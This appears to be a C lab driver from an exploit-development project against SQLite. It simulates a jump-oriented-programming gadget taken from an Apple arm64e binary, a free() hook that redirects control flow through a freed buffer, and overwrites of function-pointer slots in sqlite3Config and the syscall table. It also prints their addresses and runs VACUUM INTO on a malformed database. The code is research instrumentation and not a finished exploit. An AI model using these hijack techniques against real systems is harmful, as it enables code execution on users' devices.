/*
 * sim_sqllog.c - sqllog-lab driver (Linux x86_64, SQLite 3.54.0, XZone sim).
 *
 * COPY of agents/xlog-lab/sim_xlog.c + the xSqllog-hook simulation:
 *  - nb_sqllog_target(pArg, db, zSql, iStmt): lab stand-in for the SQL log
 *    callback (SQLITE_CONFIG_SQLLOG): void (*)(void*, sqlite3*, const char*, int).
 *    It logs NBSQL_HOOK with all 4 arguments and the text of zSql.
 *  - built with -DSQLITE_ENABLE_SQLLOG so sqlite3Config has xSqllog /
 *    pSqllogArg (same layout as the Apple 27.3 binary: xLog, pLogArg,
 *    xSqllog, pSqllogArg).
 *  - mode `probe` prints the real addresses of sqlite3Config.{xLog,pLogArg,
 *    xSqllog,pSqllogArg,xTestCallback,bLocaltimeFault}, gadget and target.
 *  - env NB_SQLLOG_TRACE=1 enables NBSQL_TRACE (in vdbeInvokeSqllog) and
 *    NBSQL_HOOK; NB_SQLLOG_DUMP=1 dumps each zExpanded to $NB_SQLLOG_DIR.
 *
 * Original header of sim_xlog.c follows.
 *
 * COPY of agents/jop-firstfree/sim_ff.c + the xLog-route simulation:
 *  - nb_xlog_gadget(p, rc, zMsg): lab stand-in for the arm64e gadget
 *    0x19e913078 (reads fn=[p+0x18], arg=[p+0x20], calls fn(arg));
 *  - nb_xlog_target(x): lab call target (returns 0 so it is also a benign
 *    xTestCallback for sqlite3FaultSim);
 *  - mode `probe` prints the real addresses of sqlite3Config.{xLog,pLogArg,
 *    xTestCallback,bLocaltimeFault} in this binary (non-PIE, fixed);
 *  - env NB_XLOG_TRACE=1 enables the NBXLOG_LOG / NBXLOG_RENDER traces.
 *
 * Original header of sim_jop.c follows.
 *
 * sim_jop.c - lab driver for the jop-lab experiments (Linux x86_64, XZone sim).
 *
 * Based on agents/arb-write/sim_arb.c (VACUUM main INTO on a READONLY
 * connection, same path as backupd). Adds the simulation of the arm64e JOP
 * swap xFree -> gadget 0x19e913078 (lab: arm64e gadget semantics reproduced
 * in C: for a freed buffer p, fn = *(u64*)(p+0x18), x0 = *(u64*)(p+0x20),
 * call fn(x0, ...)).
 *
 * env NB_JOP_ARM=1  : arm the hook when OP_SetCookie idx==0 is written after
 *                     the idx==301 pivot (page_size 1024 montage, patch_jop.py)
 * env NB_JOP_TRACE=1: log every sqlite3_free after arming (ptr, size, q3/q4,
 *                     first 48 bytes)  [default on]
 * env NB_JOP_CALL=1 : if q3 == &nb_jop_target (a known function address put in
 *                     the buffer content), call nb_jop_target(q4)
 * env NB_JOP_MAX=n  : max frees to log (default 40)
 * env XZ_PIVOT_LOW  : canary page low32 (optional, same as sim_arb.c)
 * env NB_SETCOOKIE / NB_FTSTAB / NB_DBG / NB_TRACE : traces from the patches
 *
 * usage: sim_jop run <malformed.db> <out.db>
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <stdint.h>
#include <sys/mman.h>
#include <signal.h>
#include <ucontext.h>
#include <execinfo.h>
#include "sqlite3.h"
#include "xz_sim.h"

static volatile uint32_t *g_canary = 0;

extern void *nb_ftstabs[32];
extern int nb_nftstab;
extern int nb_jop_armed;
extern int nb_jop_want_arm;
extern long nb_jop_free_count;
extern int nb_jop_memtrace;

int nb_jop_memtrace = 0;
int nb_ff_trace = 0;
static int g_jop_trace = 1;
static int g_jop_call = 0;
static int g_jop_bt = 0;
static int g_jop_bt_max = 3;
static long g_jop_max = 40;
static unsigned long g_jop_target_x = 0;
static int g_jop_target_hits = 0;

void nb_jop_target(unsigned long x){
  g_jop_target_x = x;
  g_jop_target_hits++;
  fprintf(stderr, "NBJOP_TARGET x=0x%016lx hits=%d\n", x, g_jop_target_hits);
}

/* ---------------- sqllog-lab additions ---------------- */
/* Writable SQL text buffer used by the OP_SqlExec payload experiments. */
unsigned char nb_sql_text[256] __attribute__((aligned(8)));
/* SQLITE_ENABLE_SQLLOG expects the application to provide this init hook
** (the shell uses it to configure SQLLOG from the environment).  No-op. */
void sqlite3_init_sqllog(void){}
extern void *nb_cfg_asys_unlink(void);
extern void *nb_cfg_asys_open(void);
int nb_ret_nonzero(void){ return 4096; }
int nb_sqllog_trace = 0;
extern void *nb_sqllog_cfg_xsqllog(void);
extern void *nb_sqllog_cfg_psqllogarg(void);
static unsigned long g_sqllog_hits = 0;
static unsigned long g_sqllog_by[4] = {0,0,0,0};
static unsigned long g_sqllog_last_arg = 0;
static unsigned long g_sqllog_min_len = (unsigned long)-1, g_sqllog_max_len = 0;
static int g_sqllog_dump = 0;

/* Lab stand-in for the SQLITE_CONFIG_SQLLOG callback:
** void (*xSqllog)(void *pArg, sqlite3 *db, const char *zSql, int iStmt). */
void nb_sqllog_target(void *pArg, void *db, const char *zSql, int iStmt){
  unsigned long len = 0;
  g_sqllog_hits++;
  if( iStmt>=0 && iStmt<4 ) g_sqllog_by[iStmt]++;
  g_sqllog_last_arg = (unsigned long)pArg;
  if( zSql ){
    len = (unsigned long)strlen(zSql);
    if( len < g_sqllog_min_len ) g_sqllog_min_len = len;
    if( len > g_sqllog_max_len ) g_sqllog_max_len = len;
  }
  fprintf(stderr, "NBSQL_HOOK n=%lu pArg=0x%016lx db=%p zSql=%p iStmt=%d len=%lu sql=%.200s\n",
          g_sqllog_hits, (unsigned long)pArg, db, (void*)zSql, iStmt, len,
          zSql ? zSql : "(null)");
  if( g_sqllog_dump ){
    const char *dir = getenv("NB_SQLLOG_DIR");
    if( dir ){
      char path[512];
      snprintf(path, sizeof(path), "%s/sql_%03lu.txt", dir, g_sqllog_hits);
      FILE *f = fopen(path, "wb");
      if( f ){ if( zSql ) fwrite(zSql, 1, strlen(zSql), f); else fwrite("(null)", 1, 6, f); fclose(f); }
    }
  }
}

/* ---------------- xlog-lab additions ---------------- */
int nb_xlog_trace = 0;
extern void *nb_xlog_cfg_xlog(void);
extern void *nb_xlog_cfg_plogarg(void);
extern void *nb_xlog_cfg_xtest(void);
extern void *nb_xlog_cfg_blocal(void);
static unsigned long g_xlog_gadget_hits = 0;
static int g_xlog_fn_big = 0;
static int g_xlog_fn_small = 0;
static unsigned long g_xlog_fn_arg = 0;

/* Call target: returns 0, so it is also a benign sqlite3FaultSim callback. */
int nb_xlog_target(unsigned long x){
  if( x > 0xffffffffUL ){
    g_xlog_fn_big++;
    g_xlog_fn_arg = x;
    fprintf(stderr, "NBXLOG_TARGET big x=0x%016lx hits_big=%d\n", x, g_xlog_fn_big);
  }else{
    g_xlog_fn_small++;
    fprintf(stderr, "NBXLOG_TARGET small x=%lu (xTestCallback/FaultSim)\n", x);
  }
  return 0;
}

/* Lab stand-in for gadget 0x19e913078: fn=[p+0x18], arg=[p+0x20], call fn(arg). */
void nb_xlog_gadget(void *p, int rc, const char *zMsg){
  unsigned long fn = ((unsigned long *)p)[3];
  unsigned long x0 = ((unsigned long *)p)[4];
  g_xlog_gadget_hits++;
  fprintf(stderr, "NBXLOG_GADGET n=%lu p=%p rc=%d fn=%016lx arg=%016lx zMsg=%.80s\n",
          g_xlog_gadget_hits, p, rc, fn, x0, zMsg ? zMsg : "(null)");
  if( fn ) ((int (*)(unsigned long))fn)(x0);
}

int nb_jop_free_hook(void *p){
  size_t sz = 0;
  size_t i;
  unsigned long q3 = 0, q4 = 0;
  sz = nb_size(p);
  if( g_jop_trace && nb_jop_free_count <= g_jop_max ){
    if( sz >= 0x28 ){
      unsigned long *q = (unsigned long *)p;
      q3 = q[3]; q4 = q[4];
    }
    fprintf(stderr, "NBJOP_FREE n=%ld p=%p sz=%zu fn(q3)=%016lx x0(q4)=%016lx bytes=",
            nb_jop_free_count, p, sz, q3, q4);
    for(i = 0; i < sz && i < 48; i++) fprintf(stderr, "%02x", ((unsigned char *)p)[i]);
    fprintf(stderr, "\n");
    if( g_jop_bt && nb_jop_free_count <= g_jop_bt_max ){
      void *bt[16]; int nbt = backtrace(bt, 16); int i;
      for(i = 1; i < nbt && i < 10; i++) fprintf(stderr, "  NBJOP_BT n=%ld [%d]=%p\n", nb_jop_free_count, i, bt[i]);
    }
  }
  {
    const char *dump = getenv("NB_JOP_DUMP1");
    if( dump && dump[0] && nb_jop_free_count == 1 ){
      FILE *f = fopen(dump, "wb");
      if( f ){ fwrite(p, 1, sz, f); fclose(f); }
    }
  }
  if( g_jop_call && sz >= 0x28 ){
    unsigned long *q = (unsigned long *)p;
    if( (void *)q[3] == (void *)nb_jop_target ){
      fprintf(stderr, "NBJOP_CALL n=%ld p=%p -> nb_jop_target(0x%016lx)\n", nb_jop_free_count, p, q[4]);
      nb_jop_target(q[4]);
      nb_jop_armed = 0;   /* one shot, like the real gadget path */
      return 1;           /* do not free (the gadget does not free p) */
    }
  }
  return 0;
}

static void nb_dump_ftstabs(const char *when){
  int i;
  for (i = 0; i < nb_nftstab && i < 32; i++) {
    unsigned char *p = (unsigned char *)nb_ftstabs[i];
    if (!p) continue;
    fprintf(stderr, "NBFTSTAB_DUMP(%s) i=%d ptr=%p iSavepoint=%08x pad=%08x pSortCsr=%p pConfig=%p pStorage=%p pGlobal=%p\n",
            when, i, (void *)p, (unsigned)*(int *)(p + 0x40), (unsigned)*(int *)(p + 0x44),
            *(void **)(p + 0x38), *(void **)(p + 0x18), *(void **)(p + 0x28), *(void **)(p + 0x30));
  }
}

static void nb_segv(int sig, siginfo_t *si, void *uc){
  void *bt[24];
  int n, i;
  fprintf(stderr, "NBSEGV sig=%d addr=%p rip=%p\n", sig, si ? si->si_addr : 0,
          (void *)((ucontext_t *)uc)->uc_mcontext.gregs[REG_RIP]);
  n = backtrace(bt, 24);
  for (i = 0; i < n; i++) fprintf(stderr, "  NBSEGV_BT[%d]=%p\n", i, bt[i]);
  if( g_canary ) fprintf(stderr, "XZ_PIVOT_AFTER_SEGV=%08x\n", *g_canary);
  fprintf(stderr, "NBJOP_SUMMARY armed=%d want=%d frees=%ld call=%d target_hits=%d target_x=0x%016lx\n",
          nb_jop_armed, nb_jop_want_arm, nb_jop_free_count, g_jop_call, g_jop_target_hits, g_jop_target_x);
  nb_dump_ftstabs("segv");
  fprintf(stderr, "NBTEMP_ASYS_AT_SEGV unlink_pcurrent=%p\n", *(void **)nb_cfg_asys_unlink());
  fprintf(stderr, "NBXLOG_SUMMARY(segv) gadget_hits=%lu fn_big=%d fn_small=%d arg=0x%016lx\n",
          g_xlog_gadget_hits, g_xlog_fn_big, g_xlog_fn_small, g_xlog_fn_arg);
  fprintf(stderr, "NBSQL_SUMMARY(segv) hits=%lu by0=%lu by1=%lu by2=%lu last_arg=0x%016lx min_len=%lu max_len=%lu\n",
          g_sqllog_hits, g_sqllog_by[0], g_sqllog_by[1], g_sqllog_by[2], g_sqllog_last_arg,
          g_sqllog_min_len==(unsigned long)-1 ? 0UL : g_sqllog_min_len, g_sqllog_max_len);
  _exit(139);
}
static void nb_install(void){
  struct sigaction sa; memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = nb_segv; sa.sa_flags = SA_SIGINFO;
  sigaction(SIGSEGV, &sa, 0); sigaction(SIGBUS, &sa, 0);
}

unsigned char xz_fake_leaf[4096] __attribute__((used));

int main(int argc, char **argv) {
  sqlite3 *db = 0;
  char sql[2048];
  char *err = 0;
  int rc;
  const char *low, *v;
  void *probe;
  uintptr_t base;
  nb_install();
  if (argc >= 2 && strcmp(argv[1], "probe") == 0) {
    printf("NBXLOG_ADDR xlog=%p plogarg=%p xsqllog=%p psqllogarg=%p xtest=%p blocal=%p gadget=%p target=%p sql_text=%p\n",
           nb_xlog_cfg_xlog(), nb_xlog_cfg_plogarg(), nb_sqllog_cfg_xsqllog(),
           nb_sqllog_cfg_psqllogarg(), nb_xlog_cfg_xtest(),
           nb_xlog_cfg_blocal(), (void *)nb_xlog_gadget, (void *)nb_sqllog_target,
           (void *)nb_sql_text);
    printf("NBTEMP_ADDR asys_unlink_slot=%p asys_open_slot=%p ret_nonzero=%p\n",
           nb_cfg_asys_unlink(), nb_cfg_asys_open(), (void *)nb_ret_nonzero);
    return 0;
  }
  if (argc < 4 || strcmp(argv[1], "run") != 0) {
    fprintf(stderr, "usage: %s run <db> <out> | %s probe\n", argv[0], argv[0]);
    return 1;
  }
  v = getenv("NB_JOP_ARM");
  if( v && v[0]=='1' ){ nb_jop_want_arm = 1; }
  v = getenv("NB_JOP_CALL");
  if( v && v[0]=='1' ){ g_jop_call = 1; }
  v = getenv("NB_JOP_TRACE");
  if( v && v[0]=='0' ){ g_jop_trace = 0; }
  v = getenv("NB_JOP_BT");
  if( v && v[0]=='1' ){ g_jop_bt = 1; }
  v = getenv("NB_FF_TRACE");
  if( v && v[0]=='1' ){ nb_ff_trace = 1; }
  v = getenv("NB_XLOG_TRACE");
  if( v && v[0]=='1' ){ nb_xlog_trace = 1; }
  v = getenv("NB_SQLLOG_TRACE");
  if( v && v[0]=='1' ){ nb_sqllog_trace = 1; }
  v = getenv("NB_SQLLOG_DUMP");
  if( v && v[0]=='1' ){ g_sqllog_dump = 1; }
  v = getenv("NB_JOP_MEMTRACE");
  if( v && v[0]=='1' ){ nb_jop_memtrace = 1; }
  v = getenv("NB_JOP_MAX");
  if( v && v[0] ){ g_jop_max = atol(v); }
  v = getenv("NB_TEMP_ASYS");
  if( v && v[0]=='1' ){
    *(void **)nb_cfg_asys_unlink() = (void *)nb_ret_nonzero;
    fprintf(stderr, "NBTEMP_ASYS_SET slot=%p -> %p\n", nb_cfg_asys_unlink(), (void *)nb_ret_nonzero);
  }
  fprintf(stderr, "NBJOP_SETUP want_arm=%d call=%d trace=%d max=%ld target=%p\n",
          nb_jop_want_arm, g_jop_call, g_jop_trace, g_jop_max, (void *)nb_jop_target);
  low = getenv("XZ_PIVOT_LOW");
  if (low && low[0]) {
    probe = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (probe == MAP_FAILED) { perror("probe mmap"); return 1; }
    base = (((uintptr_t)probe & ~(uintptr_t)0xffffffffULL)
            | (uintptr_t)(strtoull(low, 0, 16) - 0x1000));
    munmap(probe, 0x1000);
    void *m = mmap((void *)base, 0x4000, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (m == MAP_FAILED) { perror("canary mmap"); return 1; }
    g_canary = (volatile uint32_t *)(base + 0x1000);
    *g_canary = 0x11111111u;
    fprintf(stderr, "XZ_PIVOT_CANARY=%p low=%08x\n", (void *)g_canary,
            (unsigned)(uintptr_t)g_canary);
  }
  fprintf(stderr, "XZ_FAKE_LEAF_ADDR=%p\n", (void *)xz_fake_leaf);
  rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "open(%s) rc=%d: %s\n", argv[2], rc,
            db ? sqlite3_errmsg(db) : "(no db)");
    return 2;
  }
  remove(argv[3]);
  snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", argv[3]);
  rc = sqlite3_exec(db, sql, 0, 0, &err);
  printf("VACUUM main INTO '%s': rc=%d extended=%d err=%s\n",
         argv[3], rc, sqlite3_extended_errcode(db), err ? err : "(none)");
  sqlite3_free(err);
  sqlite3_close(db);
  if( g_canary ) fprintf(stderr, "XZ_PIVOT_VALUE=%08x qword=%08x%08x\n", *g_canary,
        ((volatile uint32_t *)g_canary)[1], ((volatile uint32_t *)g_canary)[0]);
  fprintf(stderr, "NBJOP_SUMMARY armed=%d want=%d frees=%ld call=%d target_hits=%d target_x=0x%016lx\n",
          nb_jop_armed, nb_jop_want_arm, nb_jop_free_count, g_jop_call, g_jop_target_hits, g_jop_target_x);
  nb_dump_ftstabs("end");
  fprintf(stderr, "NBTEMP_ASYS_AT_END unlink_pcurrent=%p\n", *(void **)nb_cfg_asys_unlink());
  fprintf(stderr, "NBXLOG_SUMMARY gadget_hits=%lu fn_big=%d fn_small=%d arg=0x%016lx\n",
          g_xlog_gadget_hits, g_xlog_fn_big, g_xlog_fn_small, g_xlog_fn_arg);
  if( g_sqllog_hits ){
    fprintf(stderr, "NBSQL_SUMMARY hits=%lu by0=%lu by1=%lu by2=%lu last_arg=0x%016lx min_len=%lu max_len=%lu\n",
            g_sqllog_hits, g_sqllog_by[0], g_sqllog_by[1], g_sqllog_by[2], g_sqllog_last_arg,
            g_sqllog_min_len==(unsigned long)-1 ? 0UL : g_sqllog_min_len, g_sqllog_max_len);
  }
  return rc == SQLITE_OK ? 0 : 3;
}
